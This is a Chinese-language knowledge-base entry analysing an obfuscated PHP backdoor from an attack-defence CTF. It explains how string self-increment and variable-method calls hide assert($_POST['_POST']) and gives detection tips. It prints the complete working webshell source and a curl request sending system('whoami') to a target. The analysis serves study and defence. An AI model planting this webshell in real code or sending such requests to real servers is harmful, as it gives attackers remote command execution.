---
id: code-analysis-reverse-obfuscation-php-self-increment-variable-method-webshell-analysis
title: 自增拼接 + 可变方法混淆的预留 PHP 后门分析：Bar() 逐次自增拼出 assert、variable() 拼出 _POST，var_dump 还原 assert($_POST['_POST']) 后直接发命令
type: scenario
domain: code-analysis
path: code-analysis/reverse/obfuscation
technique: php-self-increment-variable-method-webshell-analysis
tags:
- php
- webshell
- obfuscation
- self-increment
- variable-function
- static-analysis
- var-dump
- awd
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-17'
verification:
  verified_by: V1338
  verified_at: '2026-12-17T00:05:14+08:00'
  notes: 已对照原文与截图核对：Bar() 的 4+13+1+1 次自增拼出 assert、variable() 的 14+1+3+1 次自增拼出 _POST（与卡片 PoC 注释一致）、$foo->$funcname($bb) 可变方法/变量变量链、var_dump 输出 string(5) _POST 与 string(6) assert、curl --data _POST=system('whoami'); 验证均与原文及图 06/07 一致；无比赛名/URL/作者/文章ID，domain==path 首段正确，affected_versions 为空正确
url: /docs/code-analysis/reverse/obfuscation/code-analysis-reverse-obfuscation-php-self-increment-variable-method-webshell-analysis/
draft: false
kb_aliases:
- 预置后门 var_dump 分析
- 字符串自增 混淆后门
- 可变方法 后门分析
- assert($_POST['_POST'])
- AWD 预留后门分析
---

## 一句话结论

AWD 预留后门常被字符串自增 + 可变方法/可变函数混淆成看不到 `assert`、`_POST` 字面的代码：`$foo->$funcname($bb)` 经 `Foo::Variable()` 的 `$this->$name()` 调 `Bar()`，`Bar()` 用 `$__='a'` 逐次 `++` 拼出 `assert`；`variable()` 用 `$_='A'` 逐次 `++` 拼出 `_POST`，`${variable()}[variable()]` 即 `$_POST['_POST']`。用 `var_dump`/xdebug 打印中间字符串即可还原出后门用法 `assert($_POST['_POST'])`，再用 `curl --data "_POST=system('whoami');"` 验证执行。

## 原理

- **自增造串**：PHP 对字符串做 `++` 按字典序自增（`'a'++`→`'b'`…）。`Bar()` 里 `$a1='a'`、`$a2='e'`（4 次自增）、`$a3='r'`、`$a4='s'`、`$a5='t'`，拼接 `$a1.$a4.$a4.$a2.$a3.$a5` 得 `"assert"`；`variable()` 里 `'A'` 自增 14 次到 `'O'`，再取 `'P'`、`'S'`、`'T'`，拼出 `"_POST"`。
- **可变方法链**：`$foo = new Foo(); $funcname = "Variable"; $foo->$funcname($bb);` 调用 `Foo::Variable($bb)`；方法内 `$name='Bar'; $b=$this->$name();` 调 `Bar()` 得到 `"assert"`，再 `$b($c)` 即 `assert($c)`——变量函数调用，静态扫描看不到 assert 字面。
- **可变变量取超全局**：`$bb=${variable()}[variable()]` 等价于 `${'_POST'}['_POST']` 即 `$_POST['_POST']`；后门参数名不是常见的 `cmd`/`pass`，必须还原后才能用。
- **还原手段**：在返回前加 `var_dump($a)`/`var_dump($b)` 或直接本地执行，借 xdebug 的 var_dump 输出（`string(5) "_POST"`、`string(6) "assert"`）与 assert 调用栈确认函数名、超全局名与参数键。
- **版本边界**：`assert("字符串")` 动态字符串断言在 PHP 5.x/7.0 可用，PHP 7.1+ 报 `Cannot call assert() with string argument dynamically`，PHP 8 移除字符串断言；遇到高版本需另找执行方式。

## 触发条件

- 存在预留/混淆的 PHP 后门文件，使用字符串自增、可变函数/可变方法或变量变量隐藏 sink 名与参数名。
- 能读取源码（或有本地/HTTP 可执行环境）以运行 var_dump 验证。

## 利用步骤

1. 通读源码：标出所有 `$a(...)`/`$this->$name()`/`${...}[...]` 动态调用点。
2. 对 `Bar()`/`variable()` 的拼接表达式手算或运行，得到 `assert` 与 `_POST`（或加 `var_dump` 让 xdebug 直接打印）。
3. 拼出完整后门调用：`assert($_POST['_POST'])`。
4. 用 `curl --data "_POST=system('whoami');"` 请求该文件验证执行；随后换 `cat flag*` 等命令。

## PoC

```php
<?php
class Foo {
    function Variable($c) {
        $name = 'Bar';
        $b = $this->$name();   // Bar() -> "assert"
        $b($c);                // assert($c)
    }
    function Bar() {
        $__ = 'a';
        $a1 = $__;
        $__++;$__++;$__++;$__++;            // e
        $a2 = $__;
        $__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++;$__++; // r
        $a3 = $__++;
        $a4 = $__++;                        // s
        $a5 = $__;                          // t
        return $a1.$a4.$a4.$a2.$a3.$a5;     // "assert"
    }
}
function variable() {
    $_ = 'A';
    $_++;$_++;$_++;$_++;$_++;$_++;$_++;$_++;$_++;$_++;$_++;$_++;$_++;$_++;  // O
    $b1 = $_++;
    $b2 = $_;
    $_++;$_++;$_++;
    $b3 = $_++;
    $b4 = $_;
    return '_'.$b2.$b1.$b3.$b4;              // "_POST"
}
$foo = new Foo();
$funcname = "Variable";
$bb = ${variable()}[variable()];             // $_POST['_POST']
$foo->$funcname($bb);                        // assert($_POST['_POST'])
```

```bash
curl http://target/test.php --data "_POST=system('whoami');"
```

## 变体与关联

- 关联：[[web-php-rce-no-alnum-self-increment-variable-function]]（自增构造变量函数名执行命令的攻击侧）、[[code-analysis-reverse-obfuscation-php-strreplace-padding-concat-create-function]]（PHP 预置后门静态还原的另一形态：分片 + 噪声 + create_function）。
- 变体：字符串自增换成按位取反/异或/base64 拼串；可变方法换成 `call_user_func`/`array_map` 回调。

## 检测与防御

- 静态扫描识别 `$obj->$name()`、`${...}[...]`、大量连续 `++` 与字符串拼接组合；也可用 PHP-Parser 做 AST 求值还原常量串。
- 动态：在隔离环境执行并开 xdebug，观察 var_dump/assert 栈回溯；检查预留后门文件是否仍存在。
